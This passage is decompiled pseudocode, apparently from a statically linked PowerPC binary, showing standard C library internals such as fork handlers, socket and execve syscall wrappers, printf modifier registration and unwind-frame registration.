                 0x1fffffffU) + 1;
        puVar11 = puVar13;
        do {
          puVar12 = puVar11;
          if (puVar7[3] != param_1) {
            uVar5 = puVar7[2];
            uVar3 = *puVar7;
            puVar12 = puVar11 + 6;
            uVar4 = puVar7[1];
            puVar11[3] = puVar7[3];
            *puVar11 = uVar3;
            puVar11[2] = uVar5;
            puVar11[1] = uVar4;
            uVar5 = puVar7[5];
            puVar11[4] = puVar7[4];
            puVar11[5] = uVar5;
          }
          puVar7 = puVar7 + 6;
          lVar10 = lVar10 + -1;
          puVar11 = puVar12;
        } while (lVar10 != 0);
        puVar7 = puVar13 + (((uint)((int)puVar8 + (-0x30 - (int)puVar13)) >> 3) * 0xaaaaaab &
                           0x1fffffff) * 6 + 0xc;
        lVar10 = (longlong)((int)puVar7 - (int)puVar12 >> 3) * -0x55555555;
        puVar13 = puVar12;
      }
      bVar17 = (puVar7 == puVar13) << 1;
      if (puVar7 != puVar13) {
        if ((int)lVar10 == 0) {
          bVar14 = false;
          uVar15 = 0;
        }
        else {
          uVar15 = lVar10 - 1;
          bVar14 = false;
          if ((uVar15 & 1) != 0) {
            if (!bVar1) {
              uVar9 = uVar9 - 1;
            }
            bVar14 = !bVar1;
            bVar1 = uVar9 == 0;
          }
        }
        lVar10 = ((uVar15 << 0x20) >> 0x21) + 1;
        while( true ) {
          if (!bVar1) {
            uVar9 = uVar9 - 1;
            bVar14 = true;
          }
          lVar10 = lVar10 + -1;
          if (lVar10 == 0) break;
          if (uVar9 != 0) {
            bVar14 = true;
            uVar9 = uVar9 - 1;
          }
          bVar1 = uVar9 == 0;
        }
        bVar17 = !bVar14 << 1;
        if (bVar14) {
          *(uint *)(puVar6 + 0x10) = uVar9;
        }
      }
      goto LAB_10015f4c;
    }
    bVar17 = (uVar9 == 1) << 1;
    puVar7 = puVar8 + 6;
    if (uVar9 == 1) goto LAB_10015f4c;
  }
  uVar15 = (ulonglong)(uVar9 >> 1);
  do {
    puVar13 = puVar7;
    if (param_1 == puVar7[3]) goto LAB_10015e0c;
    bVar17 = (param_1 == puVar7[9]) << 1;
    puVar13 = puVar7 + 6;
    if (param_1 == puVar7[9]) goto LAB_10015e0c;
    puVar7 = puVar7 + 0xc;
    uVar15 = uVar15 - 1;
  } while (uVar15 != 0);
LAB_10015f4c:
  sync(0);
  do {
    iVar2 = *(int *)puVar6;
    if (in_RESERVE != '\0') {
      uVar5 = storeWordConditionalIndexed(0,0,uVar16);
      *(undefined4 *)puVar6 = uVar5;
      bVar17 = 2;
    }
  } while (!(bool)(bVar17 >> 1 & 1));
  if (iVar2 < 2) {
    return;
  }
  __lll_lock_wake_private(puVar6);
  return;
}

// ---- __run_prefork_handlers @ 10016010 ----

undefined4 __run_prefork_handlers(int param_1)

{
  bool bVar1;
  code *pcVar2;
  code *pcVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined *puVar6;
  uint uVar7;
  int iVar8;
  uint *puVar9;
  code *pcVar10;
  uint uVar11;
  ulonglong uVar12;
  undefined4 *puVar13;
  uint uVar14;
  uint uVar15;
  char in_RESERVE;
  
  puVar6 = PTR_atfork_lock_100bed34;
  uVar12 = ZEXT48(PTR_atfork_lock_100bed34);
  if (param_1 != 0) {
    do {
      iVar8 = *(int *)puVar6;
      if (iVar8 != 0) break;
      if (in_RESERVE != '\0') {
        uVar4 = storeWordConditionalIndexed(1,0,uVar12);
        *(undefined4 *)puVar6 = uVar4;
      }
    } while (in_RESERVE == '\0' && iVar8 != 0);
    instructionSynchronize();
    if (iVar8 != 0) goto LAB_10016228;
  }
  while( true ) {
    uVar7 = *(uint *)(puVar6 + 0x10);
    uVar4 = *(undefined4 *)(puVar6 + 8);
    if (uVar7 == 0) {
      return uVar4;
    }
    uVar15 = uVar7 - 1;
    uVar11 = uVar7;
    uVar14 = uVar15;
    if (uVar7 - 1 < uVar7) break;
LAB_10016220:
    __libc_dynarray_at_failure(uVar7,uVar15);
LAB_10016228:
    __lll_lock_wait_private(puVar6);
  }
LAB_100160b0:
  iVar8 = *(int *)(puVar6 + 0x18);
  pcVar10 = *(code **)(iVar8 + uVar14 * 0x18);
  puVar13 = (undefined4 *)(iVar8 + uVar14 * 0x18);
  pcVar2 = (code *)puVar13[4];
  pcVar3 = (code *)puVar13[5];
  bVar1 = pcVar10 == (code *)0x0;
  if (!bVar1) {
    if (param_1 == 0) goto LAB_100161d0;
    sync(0);
    do {
      iVar8 = *(int *)puVar6;
      if (in_RESERVE != '\0') {
        uVar5 = storeWordConditionalIndexed(0,0,uVar12);
        *(undefined4 *)puVar6 = uVar5;
        bVar1 = true;
      }
    } while (!bVar1);
    if (iVar8 < 2) {
      (*(code *)*puVar13)();
    }
    else {
      __lll_lock_wake_private(puVar6);
      (*(code *)*puVar13)();
    }
    do {
      iVar8 = *(int *)puVar6;
      if (iVar8 != 0) break;
      if (in_RESERVE != '\0') {
        uVar5 = storeWordConditionalIndexed(1,0,uVar12);
        *(undefined4 *)puVar6 = uVar5;
      }
    } while (in_RESERVE == '\0' && iVar8 != 0);
    instructionSynchronize();
    if (iVar8 != 0) {
      __lll_lock_wait_private(puVar6);
    }
    uVar7 = *(uint *)(puVar6 + 0x10);
    iVar8 = *(int *)(puVar6 + 0x18);
  }
  uVar11 = uVar11 * 0x18 - 0x20;
  puVar9 = (uint *)(iVar8 + uVar11);
  do {
    pcVar10 = (code *)(uVar14 + 1);
    uVar15 = uVar14;
    if (uVar14 == 0) {
      return uVar4;
    }
    while (uVar14 - 1 < uVar7) {
      pcVar10 = (code *)*puVar9;
      if ((pcVar10 < pcVar2) ||
         ((pcVar10 == pcVar2 && (pcVar10 = (code *)puVar9[1], pcVar10 < pcVar3)))) {
        uVar15 = uVar14 - 1;
        uVar11 = uVar14;
        uVar14 = uVar15;
        if (uVar7 <= uVar15) goto LAB_10016220;
        goto LAB_100160b0;
      }
      uVar15 = uVar15 - 1;
      puVar9 = puVar9 + -6;
      uVar14 = uVar14 - 1;
      if (uVar15 == 0) {
        return uVar4;
      }
    }
    __libc_dynarray_at_failure();
LAB_100161d0:
    (*pcVar10)();
    uVar11 = uVar11 * 0x18 - 0x20;
    uVar7 = *(uint *)(puVar6 + 0x10);
    puVar9 = (uint *)(*(int *)(puVar6 + 0x18) + uVar11);
  } while( true );
}

// ---- __run_postfork_handlers @ 10016260 ----

void __run_postfork_handlers(int param_1,int param_2,uint param_3,uint param_4)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  code *pcVar6;
  undefined4 uVar7;
  int iVar8;
  int iVar9;
  undefined *puVar10;
  ulonglong uVar11;
  ulonglong in_r9;
  ulonglong uVar12;
  ulonglong uVar13;
  char in_RESERVE;
  ulonglong uVar14;
  
  puVar10 = PTR_atfork_lock_100bed34;
  uVar12 = ZEXT48(PTR_atfork_lock_100bed34);
  uVar11 = (ulonglong)*(uint *)(PTR_atfork_lock_100bed34 + 0x10);
  bVar1 = *(uint *)(PTR_atfork_lock_100bed34 + 0x10) == 0;
  if (!bVar1) {
    uVar13 = 0;
    while( true ) {
      iVar9 = (int)uVar13 * 0x18;
      iVar8 = *(int *)(puVar10 + 0x18) + iVar9;
      uVar3 = *(uint *)(iVar8 + 0x10);
      uVar4 = *(uint *)(iVar8 + 0x14);
      bVar1 = uVar3 == param_3;
      if ((param_3 < uVar3) || ((bVar1 && (bVar1 = uVar4 == param_4, param_4 < uVar4)))) break;
      if (param_2 == 0) {
        if (param_1 == 1) {
          pcVar6 = *(code **)(iVar8 + 8);
          in_r9 = ZEXT48(pcVar6);
          if (pcVar6 == (code *)0x0) goto LAB_100163e0;
          (*pcVar6)();
        }
        else {
          if (param_1 != 2) {
LAB_100163e0:
            uVar13 = uVar13 + 1;
            goto LAB_100163a0;
          }
          pcVar6 = *(code **)(iVar8 + 4);
          in_r9 = ZEXT48(pcVar6);
          if (pcVar6 == (code *)0x0) goto LAB_100163e0;
          (*pcVar6)();
        }
      }
      else {
        sync(0);
        do {
          iVar2 = *(int *)puVar10;
          if (in_RESERVE != '\0') {
            uVar7 = storeWordConditionalIndexed(0,0,uVar12);
            *(undefined4 *)puVar10 = uVar7;
            bVar1 = true;
          }
        } while (!bVar1);
        if (1 < iVar2) {
          __lll_lock_wake_private(puVar10);
        }
        if (param_1 == 1) {
          if (*(code **)(iVar8 + 8) != (code *)0x0) {
            (**(code **)(iVar8 + 8))();
          }
        }
        else if ((param_1 == 2) && (*(code **)(iVar8 + 4) != (code *)0x0)) {
          (**(code **)(iVar8 + 4))();
        }
        do {
          iVar8 = *(int *)puVar10;
          if (iVar8 != 0) break;
          if (in_RESERVE != '\0') {
            uVar7 = storeWordConditionalIndexed(1,0,uVar12);
            *(undefined4 *)puVar10 = uVar7;
          }
        } while (in_RESERVE == '\0' && iVar8 != 0);
        instructionSynchronize();
        if (iVar8 != 0) {
          __lll_lock_wait_private(puVar10);
        }
      }
      uVar5 = *(uint *)(puVar10 + 0x10);
      uVar11 = (ulonglong)uVar5;
      if ((uVar13 & 0xffffffff) < uVar11) {
        in_r9 = (ulonglong)*(uint *)(puVar10 + 0x18);
        iVar9 = *(uint *)(puVar10 + 0x18) + iVar9;
        if ((*(uint *)(iVar9 + 0x10) == uVar3) && (*(uint *)(iVar9 + 0x14) == uVar4)) {
          uVar13 = uVar13 + 1;
          goto LAB_100163a0;
        }
      }
      else {
        bVar1 = uVar5 == 0;
        if (bVar1) break;
        in_r9 = (ulonglong)*(uint *)(puVar10 + 0x18);
      }
      in_r9 = in_r9 + 0x10;
      uVar13 = 0;
      uVar14 = uVar11;
      if (uVar5 != 0) goto LAB_10016394;
      while( true ) {
        uVar14 = 1;
LAB_10016394:
        while( true ) {
          uVar5 = *(uint *)in_r9;
          if ((uVar3 < uVar5) ||
             ((bVar1 = uVar5 == uVar3, bVar1 &&
              (uVar5 = ((uint *)in_r9)[1], bVar1 = uVar5 == uVar4, uVar4 < uVar5)))) break;
          uVar13 = uVar13 + 1;
          in_r9 = in_r9 + 0x18;
          uVar14 = uVar14 - 1;
          if (uVar14 == 0) goto LAB_10016490;
        }
LAB_100163a0:
        bVar1 = (uVar11 & 0xffffffff) == (uVar13 & 0xffffffff);
        if ((uVar11 & 0xffffffff) <= (uVar13 & 0xffffffff)) goto LAB_10016490;
        uVar11 = (ulonglong)*(uint *)(puVar10 + 0x10);
        if ((uVar13 & 0xffffffff) < uVar11) break;
        __libc_dynarray_at_failure(*(uint *)(puVar10 + 0x10),(int)uVar13);
      }
    }
  }
LAB_10016490:
  if (param_2 != 0) {
    sync(0);
    do {
      iVar8 = *(int *)puVar10;
      if (in_RESERVE != '\0') {
        uVar7 = storeWordConditionalIndexed(0,0,uVar12);
        *(undefined4 *)puVar10 = uVar7;
        bVar1 = true;
      }
    } while (!bVar1);
    if (1 < iVar8) {
      __lll_lock_wake_private(puVar10);
      return;
    }
  }
  return;
}

// ---- __libc_atfork_freemem @ 10016560 ----

void __libc_atfork_freemem(void)

{
  int iVar1;
  undefined *__ptr;
  undefined4 uVar2;
  undefined *puVar3;
  undefined *puVar4;
  ulonglong uVar5;
  char in_RESERVE;
  byte bVar6;
  
  puVar3 = PTR_atfork_lock_100bed34;
  uVar5 = ZEXT48(PTR_atfork_lock_100bed34);
  do {
    iVar1 = *(int *)puVar3;
    if (iVar1 != 0) break;
    if (in_RESERVE != '\0') {
      uVar2 = storeWordConditionalIndexed(1,0,uVar5);
      *(undefined4 *)puVar3 = uVar2;
    }
  } while (in_RESERVE == '\0' && iVar1 != 0);
  instructionSynchronize();
  if (iVar1 != 0) {
    __lll_lock_wait_private(puVar3);
  }
  __ptr = *(undefined **)(puVar3 + 0x18);
  puVar4 = puVar3 + 0x20;
  bVar6 = (__ptr == puVar4) << 1;
  if (__ptr != puVar4) {
    free(__ptr);
  }
  *(undefined **)(puVar3 + 0x18) = puVar4;
  *(undefined4 *)(puVar3 + 0x10) = 0;
  *(undefined4 *)(puVar3 + 0x14) = 0x30;
  sync(0);
  do {
    iVar1 = *(int *)puVar3;
    if (in_RESERVE != '\0') {
      uVar2 = storeWordConditionalIndexed(0,0,uVar5);
      *(undefined4 *)puVar3 = uVar2;
      bVar6 = 2;
    }
  } while (!(bool)(bVar6 >> 1 & 1));
  if (iVar1 < 2) {
    return;
  }
  __lll_lock_wake_private(puVar3);
  return;
}

// ---- connect @ 10019d70 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = __syscall_cancel();
  return iVar1;
}

// ---- recvfrom @ 1001a0e0 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  
  sVar1 = __syscall_cancel();
  return sVar1;
}

// ---- sendto @ 1001a110 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = __syscall_cancel();
  return sVar1;
}

// ---- socket @ 1001a330 ----
int socket(int __domain,int __type,int __protocol)

{
  byte in_cr0;
  
  syscall();
  if ((in_cr0 & 1) != 0) {
    __domain = -__domain;
  }
  if ((uint)__domain < 0xfffff001) {
    return __domain;
  }
  FUN_1001a364();
  halt_baddata();
}

// ---- __getrandom_fork_subprocess @ 1001f3e0 ----

void __getrandom_fork_subprocess(void)

{
  *(undefined4 *)(PTR_state_size_100bf06c + 4) = 0;
  return;
}

// ---- __isoc23_strtoul @ 1001fe40 ----
void __isoc23_strtoul(void)

{
  FUN_1001fe50();
  halt_baddata();
}

// ---- __isoc23_strtoul_l @ 10020610 ----

void __isoc23_strtoul_l(void)

{
  ____strtoul_l_internal();
  return;
}

// ---- _Fork @ 10034210 ----
uint _Fork(void)

{
  int unaff__r2;
  uint uVar1;
  byte in_cr0;
  undefined1 auStack_1c [8];
  int local_14;
  
  local_14 = *(int *)(unaff__r2 + -0x7008);
  __abort_lock_rdlock(auStack_1c);
  uVar1 = 0x1200011;
  syscall();
  if ((in_cr0 & 1) != 0) {
    uVar1 = 0xfedfffef;
  }
  if (0xfffff000 < uVar1) {
    FUN_10034308();
    halt_baddata();
  }
  if (uVar1 == 0) {
    *(int *)(unaff__r2 + -0x7494) = unaff__r2 + -0x7494;
    syscall();
    if (PTR___getrandom_fork_subprocess_100bf2ac != (undefined *)0x0) {
      __getrandom_fork_subprocess();
    }
  }
  __abort_lock_unlock(auStack_1c);
  if (local_14 == *(int *)(unaff__r2 + -0x7008)) {
    return uVar1;
  }
  __stack_chk_fail();
}

// ---- FUN_10034c28 @ 10034c28 ----

undefined4 FUN_10034c28(void)

{
  int unaff__r2;
  undefined1 in__r10;
  void *unaff__r19;
  undefined4 unaff__r24;
  int unaff__r27;
  size_t unaff__r28;
  int in_stack_0000001c;
  int iStack00000070;
  int iStack00000074;
  undefined1 uStack000000a0;
  int in_stack_000001fc;
  
  iStack00000074 = *(int *)(unaff__r27 + 0x110);
  iStack00000070 = iStack00000074 >> 0x1f;
  *(undefined4 *)(unaff__r2 + -0x6fdc) = 0x5f;
  uStack000000a0 = in__r10;
  munmap(unaff__r19,unaff__r28);
  __abort_lock_unlock(unaff__r24);
  pthread_setcancelstate(in_stack_0000001c,(int *)0x0);
  if (in_stack_000001fc == *(int *)(unaff__r2 + -0x7008)) {
    return 0x5f;
  }
  __stack_chk_fail();
}

// ---- expand_dynamic_string_token @ 100394c0 ----

void expand_dynamic_string_token(int param_1,char *param_2)

{
  undefined4 extraout_var;
  int iVar1;
  size_t sVar2;
  uint uVar3;
  void *pvVar4;
  char *__s;
  uint uVar5;
  
  iVar1 = _dl_dst_count(param_2);
  if (iVar1 == 0) {
    strdup(param_2);
    return;
  }
  sVar2 = strlen(param_2);
  __s = *(char **)(param_1 + 0x1c8);
  if (__s == (char *)0x0) {
    if (**(char **)(param_1 + 4) != '\0') {
      __libc_assert_fail(PTR_s__l__>l_name_0_______0_____is_rtl_100bf3b8,PTR_s_dl_load_c_100bf398,
                         0x188,PTR___PRETTY_FUNCTION___8_100bf3b4);
    }
    __s = (char *)_dl_get_origin();
    *(char **)(param_1 + 0x1c8) = __s;
    if ((char *)0xfffffffd < __s + -1) goto LAB_10039608;
  }
  else if (__s == (char *)0xffffffff) {
LAB_10039608:
    uVar3 = 0;
    goto LAB_10039558;
  }
  uVar3 = strlen(__s);
LAB_10039558:
  uVar5 = *(uint *)PTR__dl_platformlen_100bf3bc;
  if (uVar5 < 0x15) {
    uVar5 = 0x15;
  }
  if (uVar5 < uVar3) {
    uVar5 = uVar3;
  }
  pvVar4 = malloc((uVar5 - 4) * iVar1 + sVar2 + 1);
  if (CONCAT44(extraout_var,pvVar4) != 0) {
    _dl_dst_substitute(param_1,param_2);
    return;
  }
  return;
}

// ---- FUN_1004dc28 @ 1004dc28 ----
void FUN_1004dc28(void)

{
  int iVar1;
  void *pvVar2;
  void *__ptr;
  undefined4 *unaff__r2;
  int unaff__r30;
  
  free_category(5,*(undefined4 *)*unaff__r2,*(undefined4 *)(unaff__r30 + -0x7fa4));
  if (*(int *)(unaff__r30 + -0x7fa0) != 0) {
    FUN_1004dc64();
    halt_baddata();
  }
  if (*(int *)(unaff__r30 + -0x7f98) != 0) {
    FUN_1004dca0();
    halt_baddata();
  }
  if (*(int *)(unaff__r30 + -0x7f90) != 0) {
    FUN_1004dcdc();
    halt_baddata();
  }
  if (*(int *)(unaff__r30 + -0x7f88) != 0) {
    FUN_1004dd18();
    halt_baddata();
  }
  if (*(int *)(unaff__r30 + -0x7f80) != 0) {
    FUN_1004dd54();
    halt_baddata();
  }
  if (*(int *)(unaff__r30 + -0x7f78) != 0) {
    FUN_1004dd90();
    halt_baddata();
  }
  iVar1 = *(int *)(unaff__r30 + -0x7fe4);
  pvVar2 = *(void **)(unaff__r30 + -0x8000);
  __ptr = *(void **)(iVar1 + 0x58);
  if (__ptr != pvVar2) {
    free(__ptr);
    *(void **)(iVar1 + 0x58) = pvVar2;
  }
  _nl_archive_subfreeres();
  return;
}

// ---- register_printf_modifier @ 100582e0 ----
undefined4 register_printf_modifier(uint *param_1)

{
  bool bVar1;
  uint uVar2;
  uint uVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined4 extraout_var;
  undefined4 *puVar6;
  void *pvVar7;
  ulonglong uVar8;
  longlong lVar9;
  longlong lVar10;
  uint *puVar11;
  uint *puVar12;
  undefined4 uVar13;
  char in_RESERVE;
  byte bVar14;
  
  puVar4 = PTR_next_bit_100bfa20;
  uVar8 = (ulonglong)*param_1;
  puVar12 = param_1;
  if (*param_1 == 0) {
LAB_1005833c:
    FUN_10058344();
    halt_baddata();
  }
  do {
    if (0xff < uVar8) goto LAB_1005833c;
    puVar12 = puVar12 + 1;
    uVar8 = (ulonglong)*puVar12;
  } while (*puVar12 != 0);
  if (*(int *)PTR_next_bit_100bfa20 - 0x10U < 8) goto LAB_1005833c;
  lVar10 = ZEXT48(PTR_next_bit_100bfa20) + 4;
  do {
    puVar11 = (uint *)lVar10;
    lVar9 = *puVar11 - uVar8;
    if (lVar9 != 0) break;
    if (in_RESERVE != '\0') {
      uVar2 = storeWordConditionalIndexed(1,0,lVar10);
      *puVar11 = uVar2;
    }
  } while (in_RESERVE == '\0' && lVar9 != 0);
  instructionSynchronize();
  if ((int)lVar9 != 0) {
    __lll_lock_wait_private(puVar11);
  }
  puVar5 = PTR___printf_modifier_table_100bfa24;
  if (*(int *)PTR___printf_modifier_table_100bfa24 == 0) {
    pvVar7 = calloc(0xff,4);
    bVar14 = (pvVar7 == (void *)0x0) << 1;
    *(void **)puVar5 = pvVar7;
    if (pvVar7 == (void *)0x0) {
      uVar13 = 0xffffffff;
      goto LAB_10058444;
    }
  }
  puVar6 = (undefined4 *)malloc(((int)puVar12 - (int)param_1) + 8);
  bVar1 = CONCAT44(extraout_var,puVar6) == 0;
  bVar14 = bVar1 << 1;
  if (bVar1) {
    uVar13 = 0xffffffff;
  }
  else {
    uVar2 = *(uint *)puVar4;
    uVar13 = *(undefined4 *)(*(int *)puVar5 + (uint)(byte)*param_1 * 4);
    puVar6[1] = 1 << (uVar2 & 0x3f);
    *(uint *)puVar4 = uVar2 + 1;
    *puVar6 = uVar13;
    wmemcpy((wchar_t *)(puVar6 + 2),(wchar_t *)(param_1 + 1),(int)puVar12 - (int)param_1 >> 2);
    uVar13 = puVar6[1];
    *(undefined4 **)(*(int *)puVar5 + (uint)(byte)*param_1 * 4) = puVar6;
  }
LAB_10058444:
  sync(0);
  do {
    uVar2 = *puVar11;
    if (in_RESERVE != '\0') {
      uVar3 = storeWordConditionalIndexed(0,0,lVar10);
      *puVar11 = uVar3;
      bVar14 = 2;
    }
  } while (!(bool)(bVar14 >> 1 & 1));
  if (1 < (int)uVar2) {
    __lll_lock_wake_private(puVar11);
    return uVar13;
  }
  return uVar13;
}

// ---- __handle_registered_modifier_mb @ 10058500 ----

undefined4 __handle_registered_modifier_mb(undefined4 *param_1,int param_2)

{
  byte *pbVar1;
  byte *pbVar2;
  uint *puVar3;
  uint uVar4;
  int iVar5;
  int *piVar6;
  byte *pbVar7;
  byte *pbVar8;
  uint uVar9;
  uint *puVar10;
  byte *pbVar11;
  int iVar12;
  
  pbVar2 = (byte *)*param_1;
  piVar6 = *(int **)(*(int *)PTR___printf_modifier_table_100bfa24 + (uint)*pbVar2 * 4);
  if (piVar6 == (int *)0x0) {
    return 1;
  }
  pbVar11 = (byte *)0x0;
  iVar5 = 0;
  iVar12 = 0;
  pbVar1 = pbVar2 + 1;
  uVar4 = (uint)*pbVar1;
  do {
    pbVar8 = pbVar1;
    puVar3 = (uint *)(piVar6 + 2);
    uVar9 = uVar4;
    if (uVar4 != 0) {
LAB_100585a8:
      while( true ) {
        puVar10 = puVar3;
        pbVar7 = pbVar8;
        if (*puVar10 != 0) break;
        if ((int)pbVar7 - (int)pbVar2 <= iVar5) goto LAB_100585f0;
        iVar12 = piVar6[1];
        piVar6 = (int *)*piVar6;
        pbVar11 = pbVar7;
        if (piVar6 == (int *)0x0) goto LAB_10058640;
        pbVar8 = pbVar1;
        puVar3 = (uint *)(piVar6 + 2);
        uVar9 = uVar4;
        iVar5 = (int)pbVar7 - (int)pbVar2;
      }
      if (uVar9 == *puVar10) {
        pbVar8 = pbVar7 + 1;
        uVar9 = (uint)*pbVar8;
        puVar3 = puVar10 + 1;
        if (*pbVar8 != 0) goto LAB_100585a8;
        if (puVar10[1] == 0) goto LAB_1005861c;
      }
LAB_100585f0:
      piVar6 = (int *)*piVar6;
      if (piVar6 == (int *)0x0) break;
      pbVar8 = pbVar1;
      puVar3 = (uint *)(piVar6 + 2);
      uVar9 = uVar4;
      goto LAB_100585a8;
    }
    while (piVar6[2] != 0) {
      piVar6 = (int *)*piVar6;
      if (piVar6 == (int *)0x0) goto LAB_10058640;
    }
LAB_1005861c:
    if (iVar5 < (int)pbVar8 - (int)pbVar2) {
      iVar12 = piVar6[1];
      pbVar11 = pbVar8;
      iVar5 = (int)pbVar8 - (int)pbVar2;
    }
    piVar6 = (int *)*piVar6;
  } while (piVar6 != (int *)0x0);
LAB_10058640:
  if (iVar12 != 0) {
    *(ushort *)(param_2 + 0xe) = (ushort)iVar12 | *(ushort *)(param_2 + 0xe);
    *param_1 = pbVar11;
    return 0;
  }
  return 1;
}

// ---- __handle_registered_modifier_wc @ 100586e0 ----

undefined4 __handle_registered_modifier_wc(int *param_1,int param_2)

{
  int *piVar1;
  int *piVar2;
  int *piVar3;
  int *piVar4;
  int *piVar5;
  int iVar6;
  int *piVar7;
  int iVar8;
  int *piVar9;
  int iVar10;
  
  piVar2 = (int *)*param_1;
  piVar4 = *(int **)(*(int *)PTR___printf_modifier_table_100bfa24 + *piVar2 * 4);
  if (piVar4 == (int *)0x0) {
    return 1;
  }
  piVar1 = piVar2 + 1;
  piVar9 = (int *)0x0;
  iVar8 = 0;
  iVar10 = 0;
  while (*piVar1 == 0) {
    while (piVar5 = piVar1, piVar4[2] != 0) {
      piVar4 = (int *)*piVar4;
      if (piVar4 == (int *)0x0) goto LAB_100587c0;
    }
LAB_1005881c:
    iVar6 = (int)piVar5 - (int)piVar2 >> 2;
    if (iVar8 < iVar6) {
LAB_100587a8:
      iVar8 = iVar6;
      iVar10 = piVar4[1];
      piVar9 = piVar5;
    }
    piVar4 = (int *)*piVar4;
    if (piVar4 == (int *)0x0) goto LAB_100587c0;
  }
  do {
    iVar6 = *piVar1;
    piVar5 = piVar1;
    piVar3 = piVar4 + 2;
    do {
      piVar7 = piVar3;
      if (*piVar7 == 0) {
        iVar6 = (int)piVar5 - (int)piVar2 >> 2;
        if (iVar6 <= iVar8) goto LAB_100587f0;
        goto LAB_100587a8;
      }
      if (*piVar7 != iVar6) goto LAB_100587f0;
      piVar5 = piVar5 + 1;
      iVar6 = *piVar5;
      piVar3 = piVar7 + 1;
    } while (iVar6 != 0);
    if (piVar7[1] == 0) goto LAB_1005881c;
LAB_100587f0:
    piVar4 = (int *)*piVar4;
  } while (piVar4 != (int *)0x0);
LAB_100587c0:
  if (iVar10 != 0) {
    *(ushort *)(param_2 + 0xe) = (ushort)iVar10 | *(ushort *)(param_2 + 0xe);
    *param_1 = (int)piVar9;
    return 0;
  }
  return 1;
}

// ---- _IO_switch_to_main_wget_area @ 10059b10 ----

void _IO_switch_to_main_wget_area(uint *param_1)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  
  puVar1 = (undefined4 *)param_1[0x17];
  uVar2 = puVar1[8];
  uVar3 = puVar1[1];
  uVar4 = puVar1[10];
  uVar5 = puVar1[2];
  *param_1 = *param_1 & 0xfffffeff;
  puVar1[10] = uVar3;
  puVar1[1] = uVar4;
  puVar1[8] = uVar5;
  puVar1[2] = uVar2;
  *puVar1 = uVar2;
  return;
}

// ---- _IO_switch_to_wget_mode @ 1005a520 ----

undefined4 _IO_switch_to_wget_mode(uint *param_1)

{
  uint *puVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  
  puVar1 = (uint *)param_1[0x17];
  uVar4 = puVar1[4];
  if (puVar1[3] < uVar4) {
    iVar3 = (**(code **)(puVar1[0x22] + 0xc))();
    if (iVar3 == -1) {
      return 0xffffffff;
    }
    puVar1 = (uint *)param_1[0x17];
    uVar4 = puVar1[4];
  }
  uVar2 = *param_1;
  if ((uVar2 & 0x100) == 0) {
    puVar1[2] = puVar1[6];
    if (puVar1[1] < uVar4) {
      puVar1[1] = uVar4;
    }
  }
  else {
    puVar1[2] = puVar1[9];
  }
  *puVar1 = uVar4;
  puVar1[5] = uVar4;
  puVar1[3] = uVar4;
  *param_1 = uVar2 & 0xfffff7ff;
  return 0;
}

// ---- FUN_1005c218 @ 1005c218 ----

undefined4 FUN_1005c218(uint *param_1)

{
  int unaff__r2;
  uint in__r10;
  
  *param_1 = in__r10 | 0x20;
  *(undefined4 *)(unaff__r2 + -0x6fdc) = 9;
  return 0xffffffff;
}

// ---- execve @ 1005ea34 ----

int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  byte in_cr0;
  
  syscall();
  if (!(bool)(in_cr0 & 1)) {
    return (int)__path;
  }
  iVar1 = __syscall_error();
  return iVar1;
}

// ---- FUN_10066c24 @ 10066c24 ----

undefined4 FUN_10066c24(void)

{
  int unaff__r2;
  
  *(undefined4 *)(unaff__r2 + -0x6fdc) = 0x4b;
  return 0xffffffff;
}

// ---- btree_handle_root_split.part.0 @ 10075cd0 ----

void btree_handle_root_split_part_0(undefined4 param_1,int *param_2,int *param_3)

{
  int iVar1;
  int iVar2;
  
  iVar2 = btree_allocate_node();
  iVar1 = *param_2;
  *(undefined4 *)(iVar2 + 4) = *(undefined4 *)(iVar1 + 4);
  memcpy((void *)(iVar2 + 0xc),(void *)(iVar1 + 0xc),0x78);
  *(int *)(iVar1 + 0x10) = iVar2;
  *(undefined4 *)(iVar1 + 0xc) = 0xffffffff;
  *(undefined4 *)(iVar1 + 4) = 1;
  *(undefined4 *)(iVar1 + 8) = 0;
  *param_3 = iVar1;
  *param_2 = iVar2;
  return;
}

// ---- __deregister_frame_info_bases.part.0 @ 100775a0 ----

int __deregister_frame_info_bases_part_0(undefined4 param_1)

{
  int iVar1;
  undefined *puVar2;
  int iVar3;
  int local_28;
  int local_24;
  
  puVar2 = PTR_version_lock_mutex_100bff74;
  iVar3 = btree_remove(PTR_version_lock_mutex_100bff74 + 0x48,param_1);
  if (iVar3 == 0) {
    if (puVar2[0x60] == '\0') {
      abort();
    }
  }
  else {
    get_pc_range(iVar3,&local_28);
    if (local_28 == local_24) {
      iVar1 = *(int *)(iVar3 + 0x10);
    }
    else {
      btree_remove(puVar2 + 0x54);
      iVar1 = *(int *)(iVar3 + 0x10);
    }
    if (iVar1 < 0) {
      free(*(void **)(iVar3 + 0xc));
      return iVar3;
    }
  }
  return iVar3;
}

// ---- __register_frame_info_bases @ 10078100 ----

void __register_frame_info_bases
               (int *param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  int local_28;
  int local_24;
  
  if (param_1 == (int *)0x0) {
    return;
  }
  if (*param_1 == 0) {
    return;
  }
  param_2[1] = param_3;
  param_2[2] = param_4;
  param_2[3] = param_1;
  *param_2 = 0xffffffff;
  param_2[4] = 0x1fe00000;
  puVar1 = PTR_version_lock_mutex_100bff74;
  btree_insert_isra_0(PTR_version_lock_mutex_100bff74 + 0x48,param_1,1,param_2);
  get_pc_range(param_2,&local_28);
  btree_insert_isra_0(puVar1 + 0x54,local_28,local_24 - local_28,param_2);
  return;
}

// ---- __register_frame_info @ 100781b0 ----

void __register_frame_info(int *param_1,undefined4 *param_2)

{
  undefined *puVar1;
  int local_28;
  int local_24;
  
